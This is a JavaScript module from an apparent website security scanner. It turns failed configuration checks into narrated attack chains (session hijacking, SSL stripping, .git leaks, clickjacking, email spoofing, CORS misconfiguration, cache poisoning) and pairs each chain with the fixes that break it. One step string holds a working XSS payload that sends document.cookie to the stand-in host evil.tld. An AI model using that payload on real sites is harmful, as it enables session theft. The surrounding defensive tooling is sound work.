// lib/attack.mjs —— 攻击路径推演：把 46 项检查还原成「别人怎么一步步打进来」
//
// 设计要点：
// 1. 每条链只有在**全部前置条件**都失败时才激活 —— 避免吓唬人。
// 2. 每条链给出**断点**：修任意一个断点即可断链。这是「用最小成本降低最大风险」的答案。
// 3. 步骤写成具体的动作，不是抽象的「存在风险」。

const HARD = (c) => c && (c.status === 'fail' || c.status === 'warn');
const SOFT = (c) => c && c.status === 'fail';

export const CHAINS = [
  {
    id: 'session-takeover',
    name: '会话劫持',
    tagline: '评论区的一段脚本，能拿到后台会话。',
    severity: 'critical',
    impact: '攻击者以你的身份登录后台，无需知道密码。',
    requires: ['csp', 'cookie_httponly'],
    steps: [
      { who: '攻击者', what: '在用户生成内容里提交 <img src=x onerror="fetch(\'//evil.tld/?c=\'+document.cookie)">' },
      { who: '浏览器', what: '没有 CSP 拦截内联脚本，事件处理器正常执行' },
      { who: '攻击者', what: '从回连请求里拿到 session 令牌' },
      { who: '攻击者', what: '把这个 Cookie 设进自己的浏览器，直接进入后台' },
    ],
    breakpoints: [
      { checkId: 'csp', how: '加一行 Content-Security-Policy（哪怕只到 report-only 阶段）' },
      { checkId: 'cookie_httponly', how: '给会话 Cookie 加 HttpOnly —— 脚本读不到 document.cookie' },
    ],
    ref: 'GitHub 2019 年的一次 XSS 就是这类链条；区别在于他们有 HttpOnly 兜住了令牌。',
  },
  {
    id: 'ssl-strip',
    name: 'SSL 剥离 / 中间人',
    tagline: '公共 WiFi 上，你的页面可以被换成另一份。',
    severity: 'critical',
    impact: '登录凭据、支付信息、会话令牌全部明文经过攻击者。',
    requires: ['hsts', 'https_redirect'],
    steps: [
      { who: '攻击者', what: '在公共 WiFi 上做 ARP 欺骗 + 伪造证书（用户点了「继续访问」）' },
      { who: '浏览器', what: '没有 HSTS 记忆，接受了一次明文 http 请求' },
      { who: '攻击者', what: '把 http 请求代理到真站点，拿到全部明文凭据' },
      { who: '用户', what: '看到的是真实页面，完全没有察觉' },
    ],
    breakpoints: [
      { checkId: 'hsts', how: '加 HSTS max-age=31536000; includeSubDomains' },
      { checkId: 'https_redirect', how: '80 端口 301 强制跳转到 HTTPS' },
    ],
    ref: 'SSLStrip 自 2009 年 Black Hat 起就是最经典的降级攻击，至今仍然有效。',
  },
  {
    id: 'source-leak',
    name: '源码与密钥泄漏 → 全站接管',
    tagline: '一个没关的目录，能拿到完整源码和密钥。',
    severity: 'critical',
    impact: '数据库密码、云厂商 AK/SK、第三方 token 全部暴露。',
    requires: ['deep_git'],
    steps: [
      { who: '攻击者', what: '用字典扫 /  .git/  /.env  /.svn/ 等常见路径' },
      { who: '服务器', what: '/.git/config 返回 200，给出仓库地址与 remote' },
      { who: '攻击者', what: '用 git-dumper 拉下完整源码与提交历史' },
      { who: '攻击者', what: '在历史提交里翻出硬编码的数据库密码与云密钥' },
      { who: '攻击者', what: '接管数据库与云账号，此时已和你的代码质量无关' },
    ],
    breakpoints: [
      { checkId: 'deep_git', how: 'location ~ /\.(git|env|svn) { return 404; }' },
    ],
    ref: '2024 年某金融科技公司的事故报告里，.git 目录暴露是唯一的入口。',
  },
  {
    id: 'clickjacking',
    name: '点击劫持',
    tagline: '透明 iframe 盖住按钮，点击落到你的页面上。',
    severity: 'high',
    impact: '在用户完全无感知的情况下完成敏感操作。',
    requires: ['x_frame_options'],
    steps: [
      { who: '攻击者', what: '做一个 100% 匹配你界面的透明 iframe 覆盖层' },
      { who: '攻击者', what: '用「恭喜中奖」诱导用户点击' },
      { who: '浏览器', what: '没有 X-Frame-Options，允许被任意站点嵌套' },
      { who: '用户', what: '实际点击的是你站点上的「确认支付」' },
    ],
    breakpoints: [
      { checkId: 'x_frame_options', how: '加 X-Frame-Options: SAMEORIGIN' },
    ],
    ref: '点击劫持不需要任何漏洞，只需要你少一个响应头。',
  },
  {
    id: 'phishing-mail',
    name: '冒充域名的钓鱼邮件',
    tagline: '发件人写的是你的域名，但不是你发的。',
    severity: 'high',
    impact: '品牌信任被直接变现，且受害者无法分辨真假。',
    requires: ['spf', 'dmarc'],
    steps: [
      { who: '攻击者', what: '用自己的服务器直接投递邮件，From 填你的域名' },
      { who: '收件服务器', what: '没有 SPF / DMARC 可查，无法判定这是伪造' },
      { who: '用户', what: '在收件箱看到「你的域名 <security@your-domain.com>」' },
      { who: '用户', what: '点击链接，在仿冒登录页输入密码' },
    ],
    breakpoints: [
      { checkId: 'spf', how: '加 v=spf1 ... -all' },
      { checkId: 'dmarc', how: '加 p=reject 的 DMARC 记录' },
    ],
    ref: '没有 DMARC 的域名是钓鱼邮件的首选马甲，且成本几乎为零。',
  },
  {
    id: 'supply-chain',
    name: '第三方脚本投毒',
    tagline: '你引用的那个 CDN，某天被人打了。',
    severity: 'high',
    impact: '所有引用该 CDN 的站点同时沦陷，包括你。',
    requires: ['sri'],
    steps: [
      { who: '攻击者', what: '攻陷一个广泛使用的小众 JS CDN' },
      { who: '攻击者', what: '把被引用的库替换成带后门的版本' },
      { who: '浏览器', what: '没有 integrity 属性，无法检测文件被篡改' },
      { who: '用户', what: '在你完全不知情的情况下执行了攻击者的代码' },
    ],
    breakpoints: [
      { checkId: 'sri', how: '给外链脚本加 integrity + crossorigin' },
    ],
    ref: '2024 年的 polyfill.io 事件影响了数十万站点，本质就是缺少 SRI。',
  },
  {
    id: 'mixed-content',
    name: '混合内容投毒',
    tagline: '地址栏是绿的，页面里有一个 http 资源。',
    severity: 'high',
    impact: 'HTTPS 的保护被局部绕过，攻击者可注入任意脚本。',
    requires: ['mixed_content'],
    steps: [
      { who: '用户', what: '通过 HTTPS 访问你的站点，地址栏显示安全' },
      { who: '攻击者', what: '在链路上劫持页面里的 http:// 资源请求' },
      { who: '攻击者', what: '返回一段 JS，它的执行上下文是你的站点' },
      { who: '攻击者', what: '完整读取 DOM、Cookie、localStorage' },
    ],
    breakpoints: [
      { checkId: 'mixed_content', how: '开启 upgrade-insecure-requests，把所有 http 资源改成 https' },
    ],
    ref: '混合内容是「看起来上了 HTTPS，实际仍可被投毒」的典型形态。',
  },
  {
    id: 'cors-exfil',
    name: '跨域越权读取',
    tagline: '别人的网站，能用你的用户身份读你的接口。',
    severity: 'high',
    impact: '用户数据被批量拖走，且不产生任何告警。',
    requires: ['cors_wildcard'],
    steps: [
      { who: '攻击者', what: '做一个钓鱼页面，用 fetch 请求你的 API' },
      { who: '你的服务器', what: '返回 Access-Control-Allow-Origin: * 且 Allow-Credentials: true' },
      { who: '浏览器', what: '放行跨域读取，把响应交给攻击者的页面' },
      { who: '攻击者', what: '以用户身份批量拉取数据' },
    ],
    breakpoints: [
      { checkId: 'cors_wildcard', how: '把 Allow-Origin 收敛到精确白名单' },
    ],
    ref: 'CORS 配错是「越权读取」最常见的来源，且不会产生任何告警。',
  },
  {
    id: 'wildcard-phish',
    name: '泛解析钓鱼',
    tagline: 'login.your-domain.com 指向的不是你。',
    severity: 'medium',
    impact: '攻击者可以用你域名下任意子域做可信钓鱼页。',
    requires: ['wildcard_dns'],
    steps: [
      { who: '攻击者', what: '发现 *.your-domain.com 全部解析到同一个 IP' },
      { who: '攻击者', what: '搭一个仿冒登录页，用 pay.your-domain.com 访问' },
      { who: '用户', what: '看到域名后缀是你，放下戒心' },
    ],
    breakpoints: [
      { checkId: 'wildcard_dns', how: '只显式声明需要的子域，不要用 *. 兜底' },
    ],
    ref: '泛解析是品牌钓鱼成本最低的入口之一。',
  },
  {
    id: 'cache-poison',
    name: '边缘缓存投毒',
    tagline: '边缘缓存里，存着攻击者的那版页面。',
    severity: 'medium',
    impact: '一次投毒，全量用户受影响，且持续到缓存过期。',
    requires: ['cache_validator'],
    steps: [
      { who: '攻击者', what: '构造带恶意 Host 头的请求' },
      { who: '边缘节点', what: '没有 Vary / 校验器约束，把这版响应缓存下来' },
      { who: '所有用户', what: '拿到被投毒的页面，正常访问却看到攻击者的内容' },
    ],
    breakpoints: [
      { checkId: 'cache_validator', how: '启用 ETag / Last-Modified 并配置正确的 Vary' },
    ],
    ref: '缓存投毒是边缘架构下最容易被忽略的一类风险。',
  },
];

const SEVERITY_ORDER = { critical: 0, high: 1, medium: 2, low: 3 };

export function evaluateChains(checks) {
  const byId = Object.fromEntries(checks.map((c) => [c.id, c]));
  const active = [];
  const dormant = [];

  for (const chain of CHAINS) {
    const missing = chain.requires.filter((id) => !byId[id]);
    if (missing.length > 0) continue;
    const openReqs = chain.requires.filter((id) => HARD(byId[id]));
    // 只有明确 pass 才算「这一环守住了」。N/A 是「没测到」，不能当成已满足，
    // 否则 https_redirect 未探测时 SSL 剥离链会被误报成「已阻断」。
    const blockedReqs = chain.requires.filter((id) => byId[id].status === 'pass');
    const unknownReqs = chain.requires.filter((id) => byId[id].status === 'na' || byId[id].status === 'error');
    const allOpen = openReqs.length === chain.requires.length;
    const partiallyOpen = openReqs.length > 0 && !allOpen;
    if (unknownReqs.length > 0 && !allOpen) {
      dormant.push({
        id: chain.id,
        name: chain.name,
        tagline: chain.tagline,
        unknown: unknownReqs.map((id) => byId[id].title),
        blockedBy: blockedReqs.map((id) => byId[id].title),
        reason: 'unknown',
      });
      continue;
    }

    if (allOpen) {
      active.push({
        ...chain,
        confidence: chain.requires.every((id) => SOFT(byId[id])) ? 'high' : 'medium',
        openRequirements: openReqs.map((id) => ({ id, title: byId[id].title, status: byId[id].status })),
        breakpoints: chain.breakpoints.map((b) => ({ ...b, title: byId[b.checkId] ? byId[b.checkId].title : b.checkId })),
      });
    } else if (partiallyOpen) {
      dormant.push({
        id: chain.id,
        name: chain.name,
        tagline: chain.tagline,
        blockedBy: chain.requires.filter((id) => !openReqs.includes(id)).map((id) => byId[id].title),
      });
    }
  }

  active.sort((a, b) => SEVERITY_ORDER[a.severity] - SEVERITY_ORDER[b.severity]);

  return {
    active,
    dormant,
    total: CHAINS.length,
    headline: active.length === 0
      ? '没有发现可完整走通的攻击链'
      : '存在 ' + active.length + ' 条可走通的攻击链，最严重的是「' + active[0].name + '」',
    mostLikely: active[0] || null,
  };
}
